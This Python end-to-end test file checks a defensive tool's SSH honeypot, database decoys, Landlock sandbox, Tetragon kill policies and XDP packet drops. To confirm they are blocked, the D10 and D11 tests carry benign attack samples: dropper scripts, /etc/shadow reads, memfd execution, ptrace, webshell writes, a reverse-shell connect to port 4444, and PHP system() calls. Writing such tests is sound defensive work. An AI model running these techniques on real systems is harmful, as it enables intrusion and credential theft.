"""E2E Domains D09..D12: SSH+Decoys (Redis/MySQL/Postgres/ES), Landlock Sandbox, Tetragon SIGKILL, XDP eBPF."""
from __future__ import annotations

import os
import signal
import socket
import sqlite3
import struct
import subprocess
import sys
import tempfile
import time
from pathlib import Path

from harness import HALDIR_BIN, HaldirDaemon, SuiteRunner, raw_http, run_cmd, wait_until


def run_d09_ssh_and_all_decoy_services(runner: SuiteRunner) -> None:
    def test_ssh_and_four_decoys() -> str:
        with tempfile.TemporaryDirectory() as td:
            d = Path(td)
            cfg = d / "h.toml"
            run_cmd([HALDIR_BIN, "init", "--output", str(cfg), "--data-dir", str(d / "data")])
            cfg.write_text(f"""
mode = "standalone"
shadow_mode = false
trusted_proxies = ["127.0.0.1/8"]
[http]
enabled = true
listen_addr = "127.0.0.1:18800"
admin_listen_addr = "127.0.0.1:19800"
[ssh]
enabled = true
listen_addr = "127.0.0.1:12222"
host_key_path = "{d}/data/ssh_host_ed25519_key"
accepted_credentials = ["deploy:HaldirE2ePass99!"]
reject_first_n_auth_attempts = 0
[decoy_services]
enabled = true
redis_listen_addr = "127.0.0.1:16379"
mysql_listen_addr = "127.0.0.1:13306"
postgres_listen_addr = "127.0.0.1:15432"
elasticsearch_listen_addr = "127.0.0.1:19200"
[storage]
sqlite_path = "{d}/data/haldir.db"
""")
            with HaldirDaemon(cfg, admin_port=19800) as daemon:
                # 1. SSH Honeypot banner & PQ KEX exchange
                with socket.create_connection(("127.0.0.1", 12222), timeout=4.0) as s:
                    s.settimeout(4.0)
                    banner = s.recv(256)
                    assert banner.startswith(b"SSH-2.0-"), f"bad SSH banner: {banner!r}"
                # Real OpenSSH client probe (bogus key -> cleanly rejected by strict auth policy)
                cp_ssh = run_cmd([
                    "ssh", "-o", "BatchMode=yes", "-o", "StrictHostKeyChecking=no",
                    "-o", "UserKnownHostsFile=/dev/null", "-o", "ConnectTimeout=4",
                    "-p", "12222", "baduser@127.0.0.1", "id",
                ], check=False)
                assert cp_ssh.returncode != 0, "bogus SSH user should be rejected"

                # Valid SSH credential login + real Ubuntu 24.04 VFS shell command & pipe execution!
                askpass = d / "askpass.sh"
                askpass.write_text("#!/bin/sh\necho 'HaldirE2ePass99!'\n")
                os.chmod(askpass, 0o700)
                cp_vfs = run_cmd(
                    [
                        "ssh", "-o", "StrictHostKeyChecking=no", "-o", "UserKnownHostsFile=/dev/null",
                        "-o", "PreferredAuthentications=password", "-o", "PubkeyAuthentication=no",
                        "-o", "ConnectTimeout=5", "-p", "12222", "deploy@127.0.0.1",
                        "uname -a; cat /etc/passwd | head -n 2",
                    ],
                    env={"SSH_ASKPASS": str(askpass), "SSH_ASKPASS_REQUIRE": "force", "DISPLAY": ":0"},
                    timeout=12.0,
                )
                assert "Linux" in cp_vfs.stdout and "root:x:0:0:" in cp_vfs.stdout, (
                    f"SSH Ubuntu VFS pipeline failed: out={cp_vfs.stdout!r} err={cp_vfs.stderr!r}"
                )

                # 2. Redis RESP decoy
                with socket.create_connection(("127.0.0.1", 16379), timeout=4.0) as s:
                    s.settimeout(4.0)
                    s.sendall(b"*1\r\n$4\r\nPING\r\n")
                    r1 = s.recv(1024)
                    s.sendall(b"*2\r\n$4\r\nKEYS\r\n$1\r\n*\r\n")
                    r2 = s.recv(2048)
                    assert b"PONG" in r1 or b"NOAUTH" in r1, f"unexpected Redis reply: {r1!r}"
                    assert len(r2) > 0

                # 3. MySQL v10 decoy greeting + Client Handshake Response login attempt
                with socket.create_connection(("127.0.0.1", 13306), timeout=4.0) as s:
                    s.settimeout(4.0)
                    greeting = s.recv(1024)
                    # The length of the packet and the packet can come one after the other.
                    while len(greeting) < 4 or len(greeting) < 4 + int.from_bytes(greeting[:3], "little"):
                        more = s.recv(1024)
                        assert more, f"MySQL greeting cut: {greeting!r}"
                        greeting += more
                    assert len(greeting) > 20 and greeting[4] == 10, f"bad MySQL v10 greeting: {greeting[:20]!r}"
                    # Minimal MySQL 4.1 Client Handshake Response (flags + max_pkt + charset + 23 reserved + user\0 + auth_len\0)
                    payload = struct.pack("<IIB", 0x0000A205, 16777216, 45) + (b"\x00" * 23) + b"root\x00\x00"
                    hdr = struct.pack("<I", len(payload))[:3] + b"\x01"
                    s.sendall(hdr + payload)
                    _ = s.recv(1024)

                # 4. PostgreSQL wire v3 StartupMessage
                with socket.create_connection(("127.0.0.1", 15432), timeout=4.0) as s:
                    s.settimeout(4.0)
                    kv = b"user\x00postgres\x00database\x00billing_prod\x00\x00"
                    msg = struct.pack("!II", 8 + len(kv), 196608) + kv
                    s.sendall(msg)
                    pg = s.recv(1024)
                    assert len(pg) >= 5 and pg[0:1] in (b"R", b"E"), f"unexpected Postgres wire reply: {pg[:20]!r}"

                # 5. Elasticsearch HTTP decoy
                es_resp = raw_http("127.0.0.1", 19200, b"GET /_cat/indices HTTP/1.1\r\nHost: 127.0.0.1\r\nConnection: close\r\n\r\n")
                assert b"200 OK" in es_resp[:40], f"unexpected ES decoy reply: {es_resp[:80]!r}"

                time.sleep(0.3)
                decoy_ev = int(daemon.metric_sum("haldir_decoy_service_events_total"))
                assert decoy_ev >= 4, f"expected >=4 decoy service events, got {decoy_ev}"
                return f"SSH banner+auth ok, all 4 TCP decoys (Redis/MySQL/Postgres/ES) live (events={decoy_ev})"

    runner.case("D09", "SSH honeypot + all 4 TCP Decoy Services (Redis, MySQL, PostgreSQL v3, Elastic)", test_ssh_and_four_decoys)


def run_d10_landlock_backend_sandbox(runner: SuiteRunner) -> None:
    def test_landlock_wx_confinement() -> str:
        with tempfile.TemporaryDirectory() as td:
            d = Path(td)
            app, uploads, tmp_rw = d / "app", d / "uploads", d / "tmp"
            rt_dir, rt_uploads = d / "rt", d / "rt" / "var" / "uploads"
            for p in (app, uploads, tmp_rw, rt_dir / "bin", rt_uploads):
                p.mkdir(parents=True)
            tool = rt_dir / "bin" / "tool.sh"
            tool.write_text("#!/bin/sh\necho TOOL\n")
            tool.chmod(0o755)
            (app / "index.php").write_text('<?php echo "ok"; ?>')
            worker = d / "worker.py"
            worker.write_text(f"""
import os, subprocess, sys
assert "ok" in open("{app}/index.php").read()
open("{uploads}/img.jpg", "wb").write(b"JPG")
for ro_target in ("{app}/index.php", "{app}/shell.php"):
    try:
        open(ro_target, "w").write("pwn")
        sys.exit(f"wrote RO {{ro_target}}")
    except PermissionError:
        pass
try:
    open("/etc/shadow").read()
    sys.exit("read /etc/shadow")
except PermissionError:
    pass
for dropper in ("{uploads}/drop.sh", "{tmp_rw}/drop.sh", "{rt_uploads}/drop.sh"):
    open(dropper, "w").write("#!/bin/sh\\necho PWN\\n")
    os.chmod(dropper, 0o755)
    try:
        subprocess.run([dropper], check=True)
        sys.exit(f"executed RW dropper {{dropper}}")
    except PermissionError:
        pass
assert subprocess.run(["{tool}"], stdout=subprocess.PIPE, check=True).stdout == b"TOOL\\n"
assert "tool.sh" in os.listdir("{rt_dir}/bin") and "var" in os.listdir("{rt_dir}")
subprocess.run(["/bin/echo", "x"], stdout=subprocess.DEVNULL, check=True)
assert "NoNewPrivs:\\t1" in open("/proc/self/status").read()
print("LANDLOCK_WX_VERIFIED")
""")
            cp = run_cmd([
                HALDIR_BIN, "sandbox",
                "--ro", str(app), "--ro", str(worker),
                "--rw", str(uploads), "--rw", str(tmp_rw), "--rw", str(rt_uploads),
                "--exec-dir", str(rt_dir),
                "--strict", "--", "/usr/bin/python3", str(worker),
            ])
            assert "LANDLOCK_WX_VERIFIED" in cp.stdout
            return "RO app immutable, /etc/shadow denied even as UID 0, RW upload+/tmp+upload dir below --exec-dir W^X execve denied, NoNewPrivs=1"

    runner.case("D10", "Linux Landlock W^X Backend Sandbox (`haldir sandbox --strict`)", test_landlock_wx_confinement)


def _ensure_tetragon_running() -> None:
    if Path("/var/run/tetragon/tetragon.sock").exists():
        if run_cmd(["tetra", "status"], check=False).returncode == 0:
            return
    tet_ver = "v1.8.0"
    run_cmd([
        "bash", "-c",
        f"set -euo pipefail; "
        f"curl -fsSL https://github.com/cilium/tetragon/releases/download/{tet_ver}/tetragon-{tet_ver}-amd64.tar.gz -o /tmp/tet.tgz; "
        f"rm -rf /tmp/tet-x && mkdir -p /tmp/tet-x && tar -xzf /tmp/tet.tgz -C /tmp/tet-x; "
        f"cd /tmp/tet-x/tetragon-{tet_ver}-amd64 && ./install.sh >/dev/null; "
        f"mkdir -p /etc/tetragon/tetragon.tp.d /var/run/tetragon; "
        f"printf 'tracing-policy-dir: /etc/tetragon/tetragon.tp.d\\nserver-address: unix:///var/run/tetragon/tetragon.sock\\n' > /etc/tetragon/tetragon.yaml; "
        f"systemctl daemon-reload && systemctl enable --now tetragon",
    ], timeout=90.0)
    for _ in range(30):
        if Path("/var/run/tetragon/tetragon.sock").exists() and run_cmd(["tetra", "status"], check=False).returncode == 0:
            return
        time.sleep(1.0)
    raise RuntimeError("Cilium Tetragon failed to become ready")


def run_d11_tetragon_anti_rce_sigkill(runner: SuiteRunner) -> None:
    def test_tetragon_detect_and_enforce_sigkill() -> str:
        _ensure_tetragon_running()
        worker = Path("/usr/local/bin/haldir-e2e-worker")
        run_cmd(["cp", "-L", "/usr/bin/python3", str(worker)])
        os.chmod(worker, 0o755)

        # Spawn harmless dummy child process for ptrace target (NEVER ptrace PID 1!)
        dummy = subprocess.Popen(["sleep", "120"])
        try:
            with tempfile.TemporaryDirectory() as td:
                d = Path(td)
                uploads = d / "uploads"
                uploads.mkdir()
                app = d / "app"
                app.mkdir()
                (app / "index.php").write_text("ok")
                cfg = d / "h.toml"
                run_cmd([HALDIR_BIN, "init", "--output", str(cfg), "--data-dir", str(d / "data")])
                cfg.write_text(f"""
mode = "inline"
shadow_mode = false
trusted_proxies = ["127.0.0.1/8"]
[http]
enabled = true
listen_addr = "127.0.0.1:18900"
admin_listen_addr = "127.0.0.1:19900"
upstream_url = "http://127.0.0.1:18999"
[ssh]
enabled = false
[storage]
sqlite_path = "{d}/data/haldir.db"
[tetragon]
enabled = true
grpc_endpoint = "unix:///var/run/tetragon/tetragon.sock"
""")
                pol_path = d / "haldir-anti-rce.yaml"
                with HaldirDaemon(cfg, admin_port=19900) as daemon:
                    # Phase A: detect mode (unmodified haldir tetragon emit-rce-policy!)
                    run_cmd(["tetra", "tracingpolicy", "delete", "haldir-anti-rce"], check=False)
                    run_cmd(["tetra", "tracingpolicy", "delete", "haldir-anti-rce-enforce"], check=False)
                    run_cmd([
                        HALDIR_BIN, "tetragon", "emit-rce-policy",
                        "--mode", "detect",
                        "--backend-binary", str(worker),
                        "--app-dir", str(uploads),
                        "--deny-egress",
                        "--output", str(pol_path),
                    ])
                    run_cmd(["tetra", "tracingpolicy", "add", str(pol_path)])
                    run_cmd([str(worker), "-c", 'import subprocess; subprocess.run(["/bin/sh","-c","true"], check=True)'])
                    run_cmd([str(worker), "-c", 'import os; os.setuid(65534); fd=os.memfd_create("e2e_det"); os.close(fd)'])
                    run_cmd([str(worker), "-c", f'open("{uploads}/det.php","w").write("x")'])
                    time.sleep(1.5)
                    det_trips = int(daemon.metric_sum("haldir_tetragon_trips_total"))
                    assert det_trips >= 3, f"expected >=3 detect trips, got {det_trips}"

                    # Phase B: enforce mode (LIVE KERNEL SIGKILL -9!)
                    run_cmd(["tetra", "tracingpolicy", "delete", "haldir-anti-rce"])
                    run_cmd([
                        HALDIR_BIN, "tetragon", "emit-rce-policy",
                        "--mode", "enforce",
                        "--backend-binary", str(worker),
                        "--app-dir", str(uploads),
                        "--deny-egress",
                        "--output", str(pol_path),
                    ])
                    run_cmd(["tetra", "tracingpolicy", "add", str(pol_path)])

                    # Benign operation (including php-fpm8.4-style startup memfd_create + master slowlog ptrace) -> exit 0 (0% FP)
                    benign = run_cmd([
                        str(worker), "-c",
                        f'import os; fd=os.memfd_create("opcache_jit"); os.close(fd); '
                        f'open("{app}/index.php").read(); open("{uploads}/ok.jpg","wb").write(b"J")',
                    ])
                    assert benign.returncode == 0

                    exploits = [
                        ("rce_sh", 'import os; os.execv("/bin/sh", ["/bin/sh", "-c", "echo PWN"])'),
                        ("memfd_exec", 'import os; fd=os.memfd_create("e2e_elf"); os.write(fd, open("/bin/true","rb").read()); os.execv(f"/proc/self/fd/{fd}", ["elf"])'),
                        ("webshell", f'open("{uploads}/evil.php","w").write("<?php ?>")'),
                        ("shadow", 'open("/etc/shadow").read(16)'),
                        ("ptrace", f'import ctypes, os; os.setuid(65534); ctypes.CDLL(None).ptrace(16, {dummy.pid}, 0, 0)'),
                        ("revshell", 'import socket; s=socket.socket(); s.settimeout(2); s.connect(("203.0.113.99", 4444))'),
                    ]
                    for label, code in exploits:
                        cp = subprocess.run([str(worker), "-c", code], capture_output=True, text=True, timeout=10)
                        assert cp.returncode == -signal.SIGKILL, f"{label} not SIGKILLed (rc={cp.returncode})"

                    time.sleep(1.5)
                    con = sqlite3.connect(str(d / "data/haldir.db"))
                    told = con.execute("SELECT record_json FROM audit_events WHERE record_json LIKE '%target=203.0.113.99%'").fetchall()
                    banned = con.execute("SELECT id FROM enforcement_outbox WHERE action_json LIKE '%203.0.113.99%'").fetchall()
                    con.close()
                    # Whoever controls the worker chooses the destination, which could be a payment provider.
                    assert told, "the destination 203.0.113.99 of the killed connection is in no event"
                    assert not banned, "an attacker could choose whom Haldir bans"
                    run_cmd(["tetra", "tracingpolicy", "delete", "haldir-anti-rce-enforce"], check=False)
                    return f"detect trips={det_trips}, 6/6 exploits kernel SIGKILL (-9), benign 0% FP, destination recorded and not banned"
        finally:
            dummy.kill()
            dummy.wait()
            run_cmd(["tetra", "tracingpolicy", "delete", "haldir-anti-rce"], check=False)
            run_cmd(["tetra", "tracingpolicy", "delete", "haldir-anti-rce-enforce"], check=False)

    runner.case("D11", "Cilium Tetragon v1.8.0 Anti-RCE (unmodified emit-rce-policy detect + 6/6 SIGKILL)", test_tetragon_detect_and_enforce_sigkill)

    def _fcgi_record(rec_type: int, req_id: int, content: bytes) -> bytes:
        pad = (8 - (len(content) % 8)) % 8
        return struct.pack("!BBHHBB", 1, rec_type, req_id, len(content), pad, 0) + content + (b"\x00" * pad)

    def _fcgi_nv(name: str, value: str) -> bytes:
        nb, vb = name.encode(), value.encode()
        def enc_len(n: int) -> bytes:
            return bytes([n]) if n < 128 else struct.pack("!I", n | 0x80000000)
        return enc_len(len(nb)) + enc_len(len(vb)) + nb + vb

    def _fcgi_exec_php(sock_path: str, script_path: str, timeout: float = 8.0) -> bytes:
        params = b"".join([
            _fcgi_nv("SCRIPT_FILENAME", script_path),
            _fcgi_nv("REQUEST_METHOD", "GET"),
            _fcgi_nv("QUERY_STRING", ""),
            _fcgi_nv("SERVER_PROTOCOL", "HTTP/1.1"),
            _fcgi_nv("GATEWAY_INTERFACE", "CGI/1.1"),
        ])
        payload = (
            _fcgi_record(1, 1, struct.pack("!HBBBBBB", 1, 0, 0, 0, 0, 0, 0))
            + _fcgi_record(4, 1, params)
            + _fcgi_record(4, 1, b"")
            + _fcgi_record(5, 1, b"")
        )
        out = bytearray()
        with socket.socket(socket.AF_UNIX, socket.SOCK_STREAM) as s:
            s.settimeout(timeout)
            s.connect(sock_path)
            s.sendall(payload)
            buf = bytearray()
            while True:
                try:
                    chunk = s.recv(4096)
                except (ConnectionResetError, BrokenPipeError, socket.timeout):
                    break
                if not chunk:
                    break
                buf.extend(chunk)
                while len(buf) >= 8:
                    _, rtype, _, clen, plen, _ = struct.unpack("!BBHHBB", buf[:8])
                    total = 8 + clen + plen
                    if len(buf) < total:
                        break
                    if rtype == 6:
                        out.extend(buf[8:8 + clen])
                    del buf[:total]
                    if rtype == 3:
                        return bytes(out)
        return bytes(out)

    def test_real_php_fpm_lifecycle_slowlog_and_rce_soak() -> str:
        _ensure_tetragon_running()
        # Install real Debian 13 php-fpm (PHP 8.4) to test the exact production PHP-FPM lifecycle
        if not list(Path("/usr/sbin").glob("php-fpm*")):
            run_cmd(["bash", "-c", "DEBIAN_FRONTEND=noninteractive apt-get -o DPkg::Lock::Timeout=120 update -qq && apt-get -o DPkg::Lock::Timeout=120 install -y -qq --no-install-recommends php-fpm"], timeout=120.0)
        fpm_bins = sorted(Path("/usr/sbin").glob("php-fpm*"))
        assert fpm_bins, "php-fpm binary not found after install"
        fpm_bin = str(fpm_bins[-1])
        ver = Path(fpm_bin).name.replace("php-fpm", "")
        svc = f"php{ver}-fpm"
        sock_path = f"/run/php/php{ver}-fpm.sock"
        pool_conf = Path(f"/etc/php/{ver}/fpm/pool.d/www.conf")
        slowlog = Path(f"/tmp/haldir-e2e-php{ver}-slow.log")
        uploads = Path("/tmp/haldir-e2e-php-uploads")
        webroot = Path("/tmp/haldir-e2e-php-app")
        for p in (uploads, webroot):
            p.mkdir(parents=True, exist_ok=True)
            os.chmod(p, 0o777)
        slowlog.unlink(missing_ok=True)
        orig_pool = pool_conf.read_text()
        try:
            # Configure request_slowlog_timeout = 1s (forces real master __x64_sys_ptrace!)
            pool_conf.write_text(orig_pool + f"\nrequest_slowlog_timeout = 1s\nslowlog = {slowlog}\n")
            run_cmd(["systemctl", "restart", svc])

            # Emit & load unmodified `haldir tetragon emit-rce-policy --mode enforce`
            run_cmd(["tetra", "tracingpolicy", "delete", "haldir-anti-rce"], check=False)
            run_cmd(["tetra", "tracingpolicy", "delete", "haldir-anti-rce-enforce"], check=False)
            pol_path = Path("/tmp/haldir-e2e-php-enforce.yaml")
            run_cmd([
                HALDIR_BIN, "tetragon", "emit-rce-policy",
                "--mode", "enforce",
                "--app-dir", str(uploads),
                "--output", str(pol_path),
            ])
            run_cmd(["tetra", "tracingpolicy", "add", str(pol_path)])

            # 1. 4 consecutive real `php-fpm` restarts under enforce (reset systemd StartLimitBurst counter first)
            run_cmd(["systemctl", "reset-failed", svc], check=False)
            for i in range(4):
                run_cmd(["systemctl", "restart", svc])
                st = run_cmd(["systemctl", "is-active", svc]).stdout.strip()
                assert st == "active", f"{svc} failed on restart #{i+1}: {st}"

            master_pid_before = int(run_cmd(["systemctl", "show", "-p", "MainPID", "--value", svc]).stdout.strip())
            assert master_pid_before > 1

            # 2. Trigger real `request_slowlog_timeout = 1s` -> php-fpm master invokes __x64_sys_ptrace!
            (webroot / "slow.php").write_text("<?php usleep(1500000); echo 'SLOW_OK'; ?>")
            slow_out = _fcgi_exec_php(sock_path, str(webroot / "slow.php"))
            assert b"SLOW_OK" in slow_out, f"slow.php failed: {slow_out!r}"
            time.sleep(0.3)
            master_pid_after_slow = int(run_cmd(["systemctl", "show", "-p", "MainPID", "--value", svc]).stdout.strip())
            assert master_pid_after_slow == master_pid_before, f"php-fpm master died on slowlog ptrace! ({master_pid_before} -> {master_pid_after_slow})"
            assert slowlog.exists() and slowlog.stat().st_size > 0, "php-fpm slowlog was not written"

            # 3. 40-request benign WordPress-style soak (0% FP)
            (webroot / "benign.php").write_text(
                f"<?php file_put_contents('{uploads}/ok.jpg', 'JPG'); echo 'BENIGN_OK_' . strlen(file_get_contents('{webroot}/benign.php')); ?>"
            )
            for i in range(40):
                out = _fcgi_exec_php(sock_path, str(webroot / "benign.php"))
                assert b"BENIGN_OK_" in out, f"benign soak req #{i+1} failed: {out!r}"

            # 4. Real www-data PHP 0-day RCE exploit kills:
            #    - system()/proc_open() fork a child php-fpm process that calls execve() -> Tetragon SIGKILLs the forked child
            #      (exit 137 / empty stdout, ZERO attacker output!) while keeping the PHP worker pool alive.
            #    - file_put_contents() runs in-process -> Tetragon SIGKILLs the worker directly and prevents evil.php write.
            (uploads / "evil.php").unlink(missing_ok=True)
            (webroot / "rce_sh.php").write_text("<?php $rc=0; system('/bin/sh -c \"echo PWNED_SH\"', $rc); echo 'SH_RC=' . $rc; ?>")
            (webroot / "rce_py.php").write_text("<?php $p = proc_open(['/usr/bin/python3', '-c', 'print(\"PWNED_PY\")'], [1=>['pipe','w']], $pipes); $o=''; $rc=-99; if ($p) { $o=stream_get_contents($pipes[1]); $rc=proc_close($p); } echo 'PY_OUT=' . trim($o) . ';PY_RC=' . $rc; ?>")
            (webroot / "rce_ws.php").write_text(f"<?php file_put_contents('{uploads}/evil.php', '<?php ?>'); echo 'SURVIVED_WS'; ?>")

            out_sh = _fcgi_exec_php(sock_path, str(webroot / "rce_sh.php"))
            assert b"PWNED_SH" not in out_sh and b"SH_RC=0" not in out_sh, f"rce_sh.php was NOT killed! out={out_sh!r}"

            out_py = _fcgi_exec_php(sock_path, str(webroot / "rce_py.php"))
            assert b"PWNED_PY" not in out_py and b"PY_RC=0" not in out_py, f"rce_py.php was NOT killed! out={out_py!r}"

            out_ws = _fcgi_exec_php(sock_path, str(webroot / "rce_ws.php"))
            evil_php = uploads / "evil.php"
            evil_bytes = evil_php.stat().st_size if evil_php.exists() else 0
            assert b"SURVIVED_WS" not in out_ws and evil_bytes == 0, f"rce_ws.php was NOT killed! out={out_ws!r} evil_bytes={evil_bytes}"

            # 5. Master PID is STILL alive and immediately serves benign traffic after killing all 3 RCE workers!
            master_pid_final = int(run_cmd(["systemctl", "show", "-p", "MainPID", "--value", svc]).stdout.strip())
            assert master_pid_final == master_pid_before, f"php-fpm master restarted during worker RCE kills! ({master_pid_before} -> {master_pid_final})"
            post_out = _fcgi_exec_php(sock_path, str(webroot / "benign.php"))
            assert b"BENIGN_OK_" in post_out, f"post-attack benign check failed: {post_out!r}"
            return f"real {svc} ({fpm_bin}): 5/5 restarts alive, slowlog ptrace survived (PID={master_pid_before}), 40/40 benign OK, 3/3 www-data RCE workers SIGKILLed"
        finally:
            run_cmd(["tetra", "tracingpolicy", "delete", "haldir-anti-rce-enforce"], check=False)
            pool_conf.write_text(orig_pool)
            run_cmd(["systemctl", "restart", svc], check=False)

    runner.case("D11", "Real PHP-FPM 8.4 Lifecycle + Slowlog ptrace + 40-req Benign Soak + 3/3 www-data RCE SIGKILL", test_real_php_fpm_lifecycle_slowlog_and_rce_soak)


def run_d12_xdp_ebpf_veth(runner: SuiteRunner) -> None:
    def test_xdp_attach_maps_and_drop() -> str:
        if not runner.ebpf_obj:
            raise RuntimeError("haldir-ebpf.o artifact missing; cannot verify real kernel XDP")
        # The peer lives in a namespace of its own: only then do its packets cross the veth.
        peer_ns = "haldir-e2e-peer"
        run_cmd(["ip", "link", "del", "veth-haldir0"], check=False)
        run_cmd(["ip", "netns", "del", peer_ns], check=False)
        run_cmd(["ip", "netns", "add", peer_ns])
        run_cmd(["ip", "link", "add", "veth-haldir0", "type", "veth", "peer", "name", "veth-peer0", "netns", peer_ns])
        run_cmd(["ip", "addr", "add", "10.222.0.1/24", "dev", "veth-haldir0"])
        run_cmd(["ip", "-n", peer_ns, "addr", "add", "10.222.0.2/24", "dev", "veth-peer0"])
        run_cmd(["ip", "link", "set", "veth-haldir0", "up"])
        run_cmd(["ip", "-n", peer_ns, "link", "set", "veth-peer0", "up"])

        def peer_reaches_host() -> bool:
            # Nothing listens on port 9: a refused connection is an answer, a timeout is a drop.
            probe = (
                "import socket\n"
                "try: socket.create_connection(('10.222.0.1', 9), 2)\n"
                "except ConnectionRefusedError: pass"
            )
            return run_cmd(["ip", "netns", "exec", peer_ns, sys.executable, "-c", probe], check=False).returncode == 0

        pin_dir = Path("/sys/fs/bpf/haldir-e2e")
        run_cmd(["rm", "-rf", str(pin_dir)], check=False)
        try:
            with tempfile.TemporaryDirectory() as td:
                d = Path(td)
                cfg = d / "h.toml"
                run_cmd([HALDIR_BIN, "init", "--output", str(cfg), "--data-dir", str(d / "data")])
                cfg.write_text(f"""
mode = "standalone"
shadow_mode = false
allowlist_cidrs = ["10.222.0.250/32"]
[http]
enabled = true
listen_addr = "127.0.0.1:18950"
admin_listen_addr = "127.0.0.1:19950"
[ssh]
enabled = false
[storage]
sqlite_path = "{d}/data/haldir.db"
[enforce]
ebpf_enabled = true
ebpf_pin_path = "{pin_dir}"
ebpf_interfaces = ["veth-haldir0"]
ebpf_program_path = "{runner.ebpf_obj}"
""")
                with HaldirDaemon(cfg, admin_port=19950) as daemon:
                    assert pin_dir.is_dir(), f"BPF pin dir {pin_dir} not created"
                    pinned = sorted(p.name for p in pin_dir.iterdir())
                    assert any("BLOCKLIST" in name.upper() or "ALLOWLIST" in name.upper() for name in pinned), f"missing XDP maps: {pinned}"
                    link_info = run_cmd(["ip", "-details", "link", "show", "veth-haldir0"]).stdout
                    assert "xdp" in link_info.lower(), f"XDP program not attached to veth-haldir0:\n{link_info}"
                    assert wait_until(peer_reaches_host, timeout=10), "the peer cannot reach the host even without a ban"

                    def metric(name: str, *labels: str) -> float:
                        return sum(v for k, v in daemon.metrics().items() if k.startswith(name + "{") and all(l in k for l in labels))

                    def xdp_deliveries(status: str) -> float:
                        return metric("haldir_enforcer_deliveries_total", "xdp", f'status="{status}"')

                    # Enqueue a real CIDR ban and verify XDP enforcer delivers it cleanly
                    run_cmd([HALDIR_BIN, "bans", "ban-cidr", "10.222.0.2/32", "--ttl-secs", "300", "--config", str(cfg), "--json"])
                    wait_until(lambda: xdp_deliveries("ok") + xdp_deliveries("error") >= 1)
                    assert xdp_deliveries("ok") >= 1 and xdp_deliveries("error") == 0, (
                        "XDP delivery failed: " + str({k: v for k, v in daemon.metrics().items() if "deliveries" in k})
                    )
                    assert not peer_reaches_host(), "the kernel still lets packets of the banned network through"
                    dropped = lambda: metric("haldir_xdp_packets_total", 'action="drop"')
                    assert wait_until(lambda: dropped() >= 1), "haldir_xdp_packets_total counts no dropped packet"
                    return f"XDP ELF attached on veth-haldir0, banned peer dropped ({int(dropped())} packets), pinned maps={pinned}"
        finally:
            run_cmd(["ip", "link", "del", "veth-haldir0"], check=False)
            run_cmd(["ip", "netns", "del", peer_ns], check=False)
            run_cmd(["rm", "-rf", str(pin_dir)], check=False)

    runner.case("D12", "Kernel eBPF/XDP ELF attach on veth, pinned BPF maps, enforcer sync & real packet drop", test_xdp_attach_maps_and_drop)
